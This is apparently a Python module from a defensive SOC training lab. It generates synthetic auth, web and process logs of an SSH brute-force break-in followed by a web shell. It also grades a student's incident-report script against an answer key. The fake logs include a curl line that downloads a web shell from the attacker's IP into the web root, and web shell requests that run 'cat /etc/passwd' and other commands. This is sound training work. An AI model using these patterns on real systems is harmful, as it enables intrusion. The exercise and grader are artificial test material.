"""Case 9: Incident report. Join three log sources into one timeline and write the report."""
import json
import re

import labkit
import logmaker as lm

NUMBER = 9
TITLE = "Incident report"
LEVEL = "Advanced"
AFTER = "All modules (the capstone, Module 17, is good practice first)"
TEACHES = ["parsing three time formats with `datetime.strptime`", "joining sources into one sorted timeline",
           "finding the attacker in the data, not by hand", "writing a Markdown report from code",
           "mapping what happened to MITRE ATT&CK"]
MITRE = [["T1110", "Brute Force"], ["T1078", "Valid Accounts"], ["T1105", "Ingress Tool Transfer"],
         ["T1505.003", "Server Software Component: Web Shell"], ["T1059.004", "Command and Scripting Interpreter: Unix Shell"]]
STORY = ("Friday 17:00. The web server web01 has been sending odd traffic. You have its SSH log, its web log and "
         "the process events from its security sensor. Somebody got in, planted something, and used it. "
         "Management wants a written incident report before the weekend, and the team wants the tool that "
         "writes it, so next time takes minutes instead of hours.")
TASK = [
    "Find the attacker in auth.log: the IP that had 3 or more failed logins and then an `Accepted password` "
    "(your Case 3 rule). Note the account it got into.",
    "Build a timeline of everything that involves the attacker: their lines in auth.log and access.log (by IP), "
    "and the process events run by the stolen account at or after the break-in.",
    "Convert every time to the form `2026-12-06 23:14:02` (all logs are from 2026; auth.log has no year), "
    "and sort the timeline by time.",
    "Write report.md (in the current folder) with these five headings, in this order: `## Summary`, "
    "`## Timeline`, `## Indicators`, `## MITRE ATT&CK`, `## Recommendations`.",
    "Timeline lines look like `- 2026-12-06 23:14:02 auth.log Accepted password for deploy from 203.0.113.45`. "
    "Indicators list the attacker IP, the account and the file name of anything they planted. MITRE lists at "
    "least one technique ID such as T1110. Recommendations give at least two actions.",
]
OUTPUT = ("A file called report.md in the folder you run in. Printing is optional; for example:\n"
          "Report written: report.md (23 timeline events)")
FIX_FILE = "case09_report.py"
PASS_WORDS = "writes a complete, correct incident report"
STARTER = '''
# Case 9: Incident report
# Task: read auth.log, access.log and process_events.jsonl, find the attacker,
# build one sorted timeline, and write report.md with the headings:
#   ## Summary, ## Timeline, ## Indicators, ## MITRE ATT&CK, ## Recommendations
#
# Run it yourself from the evidence folder:
#   cd soc_lab/evidence/case09
#   python3 ../../my_fixes/case09_report.py
# (report.md appears in that folder; open it to read your report.)
#
# Check it:  python3 soc_lab/lab.py check 9
#
# Write your code below this line.

'''
HINTS = [
    "Plan before coding. Three readers (one per file), each returning a list of (time, source, text) tuples. "
    "Tuples sort by their first item, so if time is a `datetime`, `sorted(events)` gives the timeline.",
    "`from datetime import datetime`. Each source has its own format: auth.log `Dec  6 23:14:02` (add the year "
    "yourself: `datetime.strptime(\"2026 \" + text, \"%Y %b %d %H:%M:%S\")`), access.log "
    "`06/Dec/2026:23:14:02 +0000` (`\"%d/%b/%Y:%H:%M:%S %z\"`, or cut off the ` +0000` first), and the JSON "
    "events `2026-12-06T23:14:02Z` (`\"%Y-%m-%dT%H:%M:%SZ\"`). Print one of each to test.",
    "Find the attacker first, then filter: an auth.log line counts if it contains the attacker IP; an access.log "
    "line if it starts with it; a process event if its user is the stolen account and its time is at or after "
    "the break-in. For the planted file, look at what the attacker requested in access.log, or at the "
    "process command lines.",
    "Fuller help. `main()`: `ip, account, broke_in = find_attacker(auth_lines)`; then `timeline = sorted(auth "
    "+ web + procs)` from the three readers with the filters; then build a list of text lines: the headings, "
    "a short summary with f-strings (IP, account, first and last time), one `- {t:%Y-%m-%d %H:%M:%S} {source} "
    "{text}` per event, the indicators, the MITRE IDs from this case, two recommendations. Write it with "
    "`Path(\"report.md\").write_text(\"\\n\".join(lines))`.",
]
REAL_SOC = ("Writing up is half of the job. Real reports follow a template (often based on NIST SP 800-61, the "
            "incident handling guide): summary for managers, timeline, scope, indicators of compromise (IOCs), "
            "root cause, and lessons learned. In a SIEM the timeline comes from one search across all sources; "
            "in DFIR work, tools like Plaso build \"super timelines\" from many artefacts. Your script is a small "
            "version of the same idea.")

HEADINGS = ["Summary", "Timeline", "Indicators", "MITRE ATT&CK", "Recommendations"]
SHELLS = ["thumb.php", "img_cache.php", "logo2.php", "upload_helper.php", "favicon.php"]
CMDS = ["id", "whoami", "uname -a", "cat /etc/passwd", "ls -la /var/www", "ps aux"]


def make(folder, rng):
    taken = set()
    attacker = labkit.attacker_ip(rng, taken)
    taken.add(attacker)
    account = rng.choice(["deploy", "webadmin", "backup"])
    shell = rng.choice(SHELLS)
    auth, web, procs = [], [], []
    key = []  # (seconds, what) for the key moments

    def ssh(t, kind, user, ip):
        known = user in lm.USERS or user == account
        auth.append((lm.at(t), lm.sshd(lm.at(t), kind, user, ip, rng, known=known)))

    def proc(t, user, image, cmd, parent):
        procs.append((t, {"time": lm.at(t).strftime("%Y-%m-%dT%H:%M:%SZ"), "host": "web01", "user": user,
                          "image": image, "command_line": cmd, "parent_image": parent}))

    def hit(t, ip, method, path, status, agent=None):
        web.append((lm.at(t), lm.access_line(lm.at(t), ip, method, path, status, rng.randint(200, 9000),
                                             agent=agent, rng=rng)))

    # normal life: customers, office logins, cron jobs (some by the same account, before the attack)
    for _ in range(rng.randint(120, 200)):
        t = rng.randint(0, 6800)
        hit(t, "100.%d.%d.%d" % (rng.randint(64, 127), rng.randint(0, 255), rng.randint(2, 250)), "GET",
            rng.choice(["/", "/shop", "/cart", "/about", "/static/js/app.js", "/images/logo.png"]), 200)
    for user in rng.sample(lm.USERS, 3):
        ip = labkit.office_ip(rng, taken)
        s = rng.randint(0, 6000)
        ssh(s, "ok", user, ip)
    for k in range(rng.randint(3, 6)):
        t = rng.randint(0, 1000) + k * 1200
        proc(t, account if k == 0 else "root", "/usr/bin/git", "git -C /var/www pull --quiet", "/usr/sbin/cron")
    # 1. brute force
    t = rng.randint(1200, 1800)
    key.append((t, "first failed login"))
    for k in range(rng.randint(15, 40)):
        t += rng.randint(1, 5) if k else 0
        ssh(t, "fail", rng.choice(lm.GUESSED + [account]), attacker)
    # 2. the break-in
    t += rng.randint(3, 20)
    ssh(t, "ok", account, attacker)
    broke_in = t
    key.append((t, "break-in"))
    # 3. look around and download a web shell
    for cmd, image in (("whoami", "/usr/bin/whoami"), ("uname -a", "/usr/bin/uname")):
        t += rng.randint(5, 40)
        proc(t, account, image, cmd, "/bin/bash")
    t += rng.randint(20, 90)
    proc(t, account, "/usr/bin/curl",
         "curl -s http://%s/s.txt -o /var/www/html/uploads/%s" % (attacker, shell), "/bin/bash")
    key.append((t, "download"))
    t += rng.randint(5, 30)
    proc(t, account, "/usr/bin/chmod", "chmod 644 /var/www/html/uploads/%s" % shell, "/bin/bash")
    # 4. use the web shell over the web
    t += rng.randint(60, 300)
    first_use = True
    for cmd in rng.sample(CMDS, rng.randint(3, 5)):
        t += rng.randint(10, 60)
        hit(t, attacker, "GET", "/uploads/%s?cmd=%s" % (shell, cmd.replace(" ", "+")), 200,
            agent="Mozilla/5.0 (compatible; x)")
        proc(t, "www-data", "/bin/sh", "sh -c %s" % cmd, "/usr/sbin/apache2")
        if first_use:
            key.append((t, "web shell use"))
            first_use = False
    # 5. log out
    t += rng.randint(30, 120)
    auth.append((lm.at(t), "%s %s sshd[%d]: Disconnected from user %s %s port %d"
                 % (lm.syslog_time(lm.at(t)), lm.HOST, rng.randint(1200, 9800), account, attacker,
                    rng.randint(40000, 65000))))
    for _ in range(rng.randint(20, 40)):
        s = rng.randint(0, 6800)
        auth.append((lm.at(s), lm.noise(lm.at(s), rng)))
    labkit.write_lines(folder / "auth.log", lm.sort_lines(auth))
    labkit.write_lines(folder / "access.log", lm.sort_lines(web))
    labkit.write_lines(folder / "process_events.jsonl",
                       [json.dumps(dict(e, id="evt-%04d" % n)) for n, (_, e) in
                        enumerate(sorted(procs, key=lambda x: x[0]), 1)])
    story = ["Guessed SSH passwords from %s until %s opened." % (attacker, account),
             "Looked around, then downloaded a web shell to /var/www/html/uploads/%s." % shell,
             "Logged out of SSH and kept using the web shell through the website."]
    want = {"ip": attacker, "account": account, "shell": shell, "broke_in": broke_in,
            "key": [(lm.at(s).strftime("%Y-%m-%d %H:%M:%S"), what) for s, what in key]}
    return story, want


def attack(folder, rng):
    story, _ = make(folder, rng)
    return story


def sections(text):
    """Split a Markdown report into {heading: body text} for '## ' headings."""
    out, name = {}, None
    for line in text.splitlines():
        m = re.match(r"^##\s+(.+?)\s*$", line)
        if m:
            name = m.group(1)
            out[name] = []
        elif name:
            out[name].append(line)
    return {k: "\n".join(v).strip() for k, v in out.items()}


def check(fix, rng):
    work = labkit.temp_workdir()
    _, want = make(work, rng)
    run = labkit.run_user(fix, work)
    problem = run.problem()
    if problem:
        return False, [problem]
    report = work / "report.md"
    if not report.exists():
        return False, ["No report.md was written in the folder your script ran in. Write it with a relative "
                       "path, `Path(\"report.md\")`."]
    text = report.read_text(encoding="utf-8", errors="replace")
    parts = sections(text)
    bad, good = [], []
    found = [h for h in HEADINGS if h in parts]
    missing = [h for h in HEADINGS if h not in parts]
    if missing:
        bad.append("Missing heading(s): " + ", ".join("## " + h for h in missing))
    elif [h for h in parts if h in HEADINGS] != HEADINGS:
        bad.append("The five headings are there but not in the order asked for.")
    else:
        good.append("All five headings are there, in order.")
    if "Summary" in found and not parts["Summary"]:
        bad.append("The Summary is empty.")
    times = []
    if "Timeline" in found:
        for line in parts["Timeline"].splitlines():
            m = re.match(r"^\s*[-*]\s+(\d{4}-\d\d-\d\d \d\d:\d\d:\d\d)\s+\S+", line)
            if m:
                times.append(m.group(1))
        if not times:
            bad.append("No timeline lines like `- 2026-12-06 23:14:02 auth.log ...` under ## Timeline.")
        elif times != sorted(times):
            bad.append("The timeline is not in time order.")
        else:
            missed = [what for when, what in want["key"] if when not in times]
            if missed:
                bad.append("The timeline is missing key moments: %s." % ", ".join(missed))
            elif len(times) > 120:
                bad.append("The timeline has %d lines: it seems to include events that are not the attacker's."
                           % len(times))
            else:
                good.append("The timeline has %d events, in order, with every key moment." % len(times))
    if "Indicators" in found:
        ind = parts["Indicators"]
        lacking = [what for what, val in (("the attacker IP", want["ip"]), ("the stolen account", want["account"]),
                                          ("the planted file", want["shell"])) if val not in ind]
        if lacking:
            bad.append("Indicators should include " + ", ".join(lacking) + ".")
        else:
            good.append("Indicators name the attacker IP, the stolen account and the planted file.")
    if "MITRE ATT&CK" in found and not re.search(r"\bT1\d{3}(\.\d{3})?\b", parts["MITRE ATT&CK"]):
        bad.append("The MITRE ATT&CK section has no technique ID like T1110.")
    if "Recommendations" in found:
        recs = [ln for ln in parts["Recommendations"].splitlines() if ln.strip()]
        if len(recs) < 2:
            bad.append("Give at least two recommendations, one per line.")
    msgs = ["Not yet: " + m for m in bad] + ["OK: " + m for m in good]
    return not bad, msgs
